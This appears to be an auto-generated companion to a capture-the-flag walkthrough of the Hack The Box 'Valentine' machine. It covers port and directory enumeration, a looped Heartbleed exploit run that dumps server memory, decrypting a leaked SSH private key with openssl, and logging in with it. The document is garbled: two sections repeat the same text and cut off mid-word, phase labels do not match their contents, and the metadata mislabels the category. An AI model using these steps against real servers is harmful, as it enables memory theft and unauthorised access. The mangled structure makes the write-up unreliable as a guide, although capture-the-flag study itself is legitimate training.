# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3E8DF3F78BC7A6F9`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Valentine/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Valentine/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon When I just come to index page, I only found Then I found 2 files from the directory /dev and from the hype_key, I can decode them The script runs and grabs memory from the target server (it’s useful to remove lines of 0): python2 32745.py {target_ip} | grep -v "00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00" We can use openssl to try to decrypt. It asks for a password… the decode of the base64 collected with heartbleed, heartbleedbelievethehype works: openssl rsa -in hype_key_encrypted -out hype_key_decrypted Then we need to force the algorithm during connection ssh -i hype_key_decrypted -o PubkeyAcceptedKeyTypes=+ssh-rsa hype@{target_ip} So of course we can try the kernel exploits, but we can try something easily and stable. We see signed of tmux in a few places. That is to say, in line 5-7 of the history, the user goes into the /.devs directory. In line 9 we see him start tm

## Concept

1, Recon When I just come to index page, I only found Then I found 2 files from the directory /dev and from the hype_key, I can decode them The script runs and grabs memory from the target server (it’s useful to remove lines of 0): python2 32745.py {target_ip} | grep -v "00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00" We can use openssl to try to decrypt. It asks for a password… the decode of the base64 collected with heartbleed, heartbleedbelievethehype works: openssl rsa -in hype_key_encrypted -out hype_key_decrypted Then we need to force the algorithm during connection ssh -i hype_key_decrypted -o PubkeyAcceptedKeyTypes=+ssh-rsa hype@{target_ip} So of course we can try the kernel exploits, but we can try something easily and stable. We see signed of tmux in a few places. That is to say, in line 5-7 of the history, the user goes into the /.devs directory. In line 9 we see him start tm

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Prerequisites

- Install: apt install fdupes

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

gobuster, wget, file, openssl

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 5.9p1 Debian 5ubuntu1.10 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   1024 96:4c:51:42:3c:ba:22:49:20:4d:3e:ec:90:cc:fd:0e (DSA)
|   2048 46:bf:1f:cc:92:4f:1d:a0:42:b3:d2:16:a8:58:31:33 (RSA)
|_  256 e6:2b:25:19:cb:7e:54:cb:0a:b9:ac:16:98:c6:7d:a9 (ECDSA)
80/tcp  open  http     Apache httpd 2.2.22 ((Ubuntu))
|_http-server-header: Apache/2.2.22 (Ubuntu)
|_http-title: Site doesn't have a title (text/html).
443/tcp open  ssl/http Apache httpd 2.2.22 ((Ubuntu))
|_http-title: Site doesn't have a title (text/html).
| ssl-cert: Subject: commonName=valentine.htb/organizationName=valentine.htb/stateOrProvinceName=FL/countryName=US
| Not valid before: 2018-02-06T00:45:25
|_Not valid after:  2019-02-06T00:45:25
|_http-server-header: Apache/2.2.22 (Ubuntu)
|_ssl-date: 2024-12-07T08:18:09+00:00; 0s from scanner time.
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
===============================================================
Gobuster v3.6
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.6
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
/index                (Status: 200) [Size: 38]
/dev                  (Status: 301) [Size: 308] [--> http://{target_ip}/dev/]
/encode               (Status: 200) [Size: 554]
/decode               (Status: 200) [Size: 552]
/omg                  (Status: 200) [Size: 153356]
/server-status        (Status: 403) [Size: 292]
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
notes.txt
To do:

1) Coffee.
2) Research.
3) Fix decoder/encoder before going live.
4) Make sure encoding/decoding is only done client-side.
5) Don't use the decoder/encoder until any of this is done.
6) Find a better way to take notes.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
root@kali# searchsploit heartbleed
-------------------------------------------------------------------------------------------------------------------------------------------- ----------------------------------------
 Exploit Title                                                                                                                              |  Path
                                                                                                                                            | (/usr/share/exploitdb/)
-------------------------------------------------------------------------------------------------------------------------------------------- ----------------------------------------
OpenSSL 1.0.1f TLS Heartbeat Extension - 'Heartbleed' Memory Disclosure (Multiple SSL/TLS Versions)                                         | exploits/multiple/remote/32764.py
OpenSSL TLS Heartbeat Extension - 'Heartbleed' Information Leak (1)                                                                         | exploits/multiple/remote/32791.c
OpenSSL TLS Heartbeat Extension - 'Heartbleed' Information Leak (2) (DTLS Support)

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
for i in $(seq 1 100000); do python2 32745.py {target_ip} | grep -v "00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00" > data_dump/data_dump$i; done

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
apt install fdupes
fdupes -rf . | grep -v '^$' > files
xargs -a files rm -v

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Valentine/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Valentine/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
